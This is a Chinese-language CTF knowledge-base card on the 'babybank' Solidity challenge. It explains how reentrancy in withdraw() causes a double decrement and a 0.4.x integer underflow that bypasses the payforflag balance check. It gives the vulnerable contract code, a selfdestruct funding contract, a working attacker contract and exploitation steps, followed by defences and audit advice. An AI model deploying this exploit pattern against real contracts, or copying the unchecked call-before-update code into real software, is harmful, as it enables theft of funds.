---
id: blockchain-solidity-reentrancy-double-decrement-underflow-flag
title: Solidity 重入重复扣减 + 0.4.x 下溢：伪造超大内部余额绕过 payforflag 门槛（babybank 题链）
type: scenario
domain: blockchain
path: blockchain/solidity
technique: solidity-reentrancy-double-decrement-underflow
tags:
- blockchain
- solidity
- reentrancy
- underflow
- ctf
- checks-effects-interactions
- selfdestruct
- evm
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V955
  verified_at: '2026-11-18T05:43:58+08:00'
  notes: 已对照原文与图01-06（含放大图）：图05内部交易显示目标→攻击合约 0.0002 ETH 一笔成功一笔带失败标记、剩余0.1998 ETH 由 payforflag 转给创建者，图06事件 sendflag 输出 king/king，与卡内'重复扣减→0.4.24下溢'结论一致，并纠正了原文'循环取币'叙述与攻击合约 flag 仅允许一次重入的矛盾；0x5af3107a4000=0.0001 ETH 核算正确。dedup：与既有 MammaMia 类重入抽干卡机制/过关条件/最终状态不同，dedup_review 成立。未在真实链上复现。
url: /docs/blockchain/solidity/blockchain-solidity-reentrancy-double-decrement-underflow-flag/
draft: false
kb_aliases:
- babybank 重入
- 2019 babybank
- profit guess withdraw payforflag
- 重入导致余额下溢
- selfdestruct 注资重入
- CTF 智能合约重入题
---

## 一句话结论

babybank 合约的 `withdraw()` 用 `call.value()` 先转 ETH、后执行 `balance[msg.sender] -= amount`；攻击合约在 fallback 中重入一次 withdraw，使同一笔余额 2 被连续扣减两次（2→0→回绕），在 Solidity 0.4.x 无溢出检查下 `balance[msg.sender]` 下溢为 `2^256-2`，直接满足 `payforflag` 的 `balance[msg.sender] >= 10000000000`，随后通过 `sendflag` 事件取得 flag。该链的关键不是把合约余额取到门槛值，而是用重入制造重复扣减再触发下溢；0.2 ETH 只需用 selfdestruct 强塞给合约，保证第一次转账能进入攻击合约 fallback。

## 原理

- **前置条件**：`profit()` 在 `level[msg.sender]==0` 时把 `balance` 与 `level` 各加 1；`guess(number)` 要求 `number == secret` 且 `level==1`，再把两者各加 1。依次调用后攻击合约地址的 `balance=2`、`level=2`（secret 可从合约存储/链上合约信息读取，文中即从合约数据中找到）。
- **漏洞函数**：
  ```solidity
  function withdraw(uint256 amount) public {
      require(amount == 2);
      require(amount <= balance[msg.sender]);
      address(msg.sender).call.value(amount * 0x5af3107a4000)();
      balance[msg.sender] -= amount;
  }
  ```
  `0x5af3107a4000` = 0.0001 ETH，`amount=2` 时每次转账 0.0002 ETH。低层 `call.value()` 会转发全部可用 gas 并执行接收方 fallback，且**返回值未检查**；扣减发生在外部调用之后，违反 checks-effects-interactions。
- **重入过程**：攻击合约 fallback 为 `require(flag == 0); flag = 1; target.withdraw(2);`。外层 withdraw 的 call 触发 fallback；内层 withdraw 中 `balance[msg.sender]` 仍为 2（外层尚未扣减），再次通过 require 并执行第二次 `call.value`；此时攻击合约 fallback 再次被调用但 `flag==1` 使 `require` 失败而 revert，第二笔 0.0002 ETH 内部转账失败并回滚，但低层 call 失败不会中断交易，内层继续执行 `balance -= 2`（2→0）。
- **下溢**：内层返回后，外层继续执行 `balance[msg.sender] -= 2`，`0 - 2` 在 Solidity 0.4.24（无内置溢出检查、未用 SafeMath）下回绕为 `2^256 - 2`，远大于 `10000000000`。
- **`payforflag`**：`require(balance[msg.sender] >= 10000000000)` 因下溢后的巨大值通过；随后 `balance[msg.sender]=0`、`owner.transfer(address(this).balance)`、`emit sendflag(md5ofteamtoken,b64email)`，攻击者拿到 flag。
- **链上证据与纠正**：内部交易记录显示成功转给攻击合约的仅 0.0002 ETH 一笔，第二次 0.0002 ETH 带失败标记，剩余 0.1998 ETH 在 `payforflag` 中转给合约创建者（owner），事件 `sendflag` 输出 `king`。目标合约总余额只有 0.2 ETH，不可能凑出 `10000000000` wei 的账面余额，因此 flag 实际来自重复扣减的下溢，而非把合约余额循环取到门槛；文中“循环取币”的表述与攻击合约只允许一次重入（flag 计数）不符。
- **selfdestruct 注资**：目标合约初始无 ETH 且没有 payable 入口，先部署带 0.2 ETH 的合约并 `selfdestruct(target)` 强制转入，绕过 receive/payable 限制，保证第一次 `call.value(0.0002 ETH)` 成功并进入 fallback。

## 触发条件

- 提款函数先进行外部调用（原生币 `call.value`/`call{value}`）再更新余额，且不检查低层调用的返回值。
- 攻击者以合约身份调用，能接收 ETH 并在 fallback/receive 中再次调用目标函数。
- 合约存在可提余额（可通过 selfdestruct 强制注资，或已有其他用户存款）。
- Solidity < 0.8 且减法未使用 SafeMath；或其它会导致重复扣减后回绕的实现。
- 调用前的计数/等级门槛可通过题目公开函数（profit/guess 等）满足。

## 利用步骤

1. 反编译/读取合约，找到 `secret` 与增余额函数（本例 profit + guess 各 +1，使 balance=2、level=2）。
2. 部署自毁合约，向目标合约强制转入少量 ETH（本例 0.2 ETH），确保 withdraw 的第一次转账能成功触发 fallback。
3. 部署攻击合约：`exploit()` 依次调用 `profit()`、`guess(secret)`、`withdraw(2)`、`payforflag(flag 参数)`；fallback 中 `require(flag==0); flag=1; withdraw(2);` 只重入一次。
4. 调用 `exploit()`；观察内部交易：一笔 0.0002 ETH 成功、第二笔失败、剩余余额转给 owner，事件 `sendflag` 输出传入的 md5/email。
5. 提交事件中的两个参数换取 flag。

## PoC

目标关键代码（反编译还原，Solidity ^0.4.23）：

```solidity
function withdraw(uint256 amount) public {
    require(amount == 2);
    require(amount <= balance[msg.sender]);
    address(msg.sender).call.value(amount * 0x5af3107a4000)();
    balance[msg.sender] -= amount;
}
function profit() public {
    require(level[msg.sender] == 0);
    balance[msg.sender] += 1;
    level[msg.sender] += 1;
}
function guess(uint256 number) public {
    require(number == secret);
    require(level[msg.sender] == 1);
    balance[msg.sender] += 1;
    level[msg.sender] += 1;
}
function payforflag(string md5ofteamtoken, string b64email) public {
    require(balance[msg.sender] >= 10000000000);
    balance[msg.sender] = 0;
    owner.transfer(address(this).balance);
    emit sendflag(md5ofteamtoken, b64email);
}
```

自毁注资：

```solidity
pragma solidity ^0.4.24;
contract Abcc {
    function kill() public payable {
        selfdestruct(address(<题目合约地址>));
    }
}
```

攻击合约：

```solidity
pragma solidity ^0.4.24;
interface BabybankInterface {
    function withdraw(uint256 amount) external;
    function profit() external;
    function guess(uint256 number) external;
    function payforflag(string md5ofteamtoken, string b64email) external;
}
contract attacker {
    BabybankInterface constant private target = BabybankInterface(<题目合约地址>);
    uint private flag = 0;
    function exploit() public payable {
        target.profit();
        target.guess(0x0000000000002f13bfb32a59389ca77789785b1a2d36c26321852e813491a1ca);
        target.withdraw(2);
        target.payforflag("king", "king");
    }
    function() external payable {
        require(flag == 0);
        flag = 1;
        target.withdraw(2);
    }
}
```

## 变体与关联

- 与 [[blockchain-solidity-reentrancy-withdraw-call-before-zero-drain]] 的区别：那张卡是重入抽干合约余额并以 `address(this).balance == 0` 作为过关条件；本卡的目标不是提币，而是利用重复扣减与 0.4.x 下溢伪造超大内部余额，绕过 `balance[msg.sender]` 门槛，最终合约多数 ETH 仍转给 owner。
- selfdestruct 强制注资的通用原理见 [[blockchain-solidity-selfdestruct-force-eth-bypass-receive]]；本卡用它保证第一次 `call.value` 成功进入 fallback。
- 整数回绕类关联：[[blockchain-solidity-transfer-underflow-balance-wrap]]、[[blockchain-solidity-integer-overflow-add-mul-transfer-mint]]（同为 0.4.x 无检查算术，但触发路径不同）。
- 变体：低层 call 返回值被检查（`require(call(...))`）时，第二次失败转账会回滚整个重入路径，下溢不成立；添加 nonReentrant 锁则链断。
- 变体：若先扣减再转账（checks-effects-interactions），内层 require 会因余额已减少而失败，同样不可重入。

## 检测与防御

- 防御：遵循 checks-effects-interactions，先 `balance[msg.sender] -= amount` 再转账；使用 OpenZeppelin `ReentrancyGuard`；检查低层 call 返回值。
- 防御：Solidity 0.8+ 自带溢出检查，或全程使用 SafeMath；不要用可回绕的 `uint` 作为权限/资格门槛。
- 检测/审计：搜索 `call.value`/`call{value}` 后仍有状态写入的函数；关注「余额检查—外部调用—余额扣减」顺序；链上监控同一交易内对同一函数的重复调用与余额异常变化。
- CTF 思路：先梳理拿 flag 的全部条件（本例：balance 门槛、level 门槛、secret），再判断哪些条件可由重入/下溢等缺陷伪造，而不是只盯着提币。
